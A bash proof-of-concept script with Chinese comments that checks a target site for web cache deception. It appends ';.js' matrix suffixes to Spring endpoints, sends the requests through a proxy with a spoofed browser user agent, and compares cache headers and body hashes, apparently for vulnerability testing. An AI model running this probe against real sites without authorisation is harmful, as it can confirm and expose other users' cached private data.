#!/usr/bin/env bash
# Spring 矩阵参数 + CDN 静态扩展名缓存 → 动态响应被缓存（Web Cache Deception）验证脚本
# 用法: bash spring_matrixsuffix_cache_deception.sh https://target.example
# 依赖: curl, sha256sum, date
set -u
T="${1:?usage: $0 https://target}"
PX="${PX:-http://127.0.0.1:21100}"     # 平台出口代理；直连环境置空 PX=
UA="${UA:-Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36}"
P="${P:-/pro/p/app/conf}"               # 待测动态端点，换成目标上任意返回 JSON 的路径
Q="?"
GAP=2
W=$(mktemp -d); trap 'rm -rf "$W"' EXIT

req() { # req <path> <outfile-prefix>
  local path="$1" pre="$2"
  if [ -n "$PX" ]; then
    curl -sS --max-time 25 -x "$PX" -A "$UA" -H 'Accept: */*' \
         -D "$W/$pre.hdr" -o "$W/$pre.body" -w '%{http_code} %{size_download}\n' "$T$path"
  else
    curl -sS --max-time 25 -A "$UA" -H 'Accept: */*' \
         -D "$W/$pre.hdr" -o "$W/$pre.body" -w '%{http_code} %{size_download}\n' "$T$path"
  fi
  grep -iE '^(date|etag|content-type|content-length|cache-control|age|x-cache|via):' "$W/$pre.hdr" | tr -d '\r' | sed "s/^/  [$pre] /"
  echo "  [$pre] sha256=$(sha256sum "$W/$pre.body" | cut -c1-16)"
}

echo "=== 1) 基线：原路径应为动态（Date 随请求变化、不缓存） ==="
sleep $GAP; req "$P" base1
sleep $GAP; req "$P" base2
echo "  判据: base1/Date != base2/Date 且 sha256 相同 => 动态响应、未被缓存"

echo "=== 2) 加矩阵后缀 ;.js：响应应与基线逐字节一致（Spring 剥离分号段） ==="
sleep $GAP; req "$P;.js" m1

echo "=== 3) 同 URL 连发 3 次：Date/ETag 冻结 => 边缘缓存命中 ==="
for i in 2 3 4; do sleep $GAP; req "$P;.js" "m$i"; done

echo "=== 4) 死路径/受保护路径阴性对照（必须仍 404 / 403） ==="
sleep $GAP; req "$P/x.js" neg1
sleep $GAP; req "/uc/u/user/infos;.js" neg2

echo
echo "=== 结论口径 ==="
echo "成立: 步骤2 body == 步骤1 body (sha256 相同) 且 步骤3 的 Date/ETag 全等"
echo "仅反射: 步骤2 body 相同但 步骤3 Date 随请求变化 -> CDN 未缓存，不成立"
echo "不成立: 步骤2 返回 404/400/HTML 错误页 -> 该网关不剥离矩阵参数，或 WAF 拦了 ';'"
echo "常见失败原因: CDN 缓存键含 query 需同 URL 同 query；目标回 Cache-Control: no-store/private 或 Set-Cookie 时不缓存；"
echo "              Spring 自定义 Filter 先按原始 URI 匹配 -> 404；;jsessionid 特例被特殊处理；"
echo "              只拿到自身公开数据不能算泄露，必须证明无凭据请求也能命中同一缓存体。"
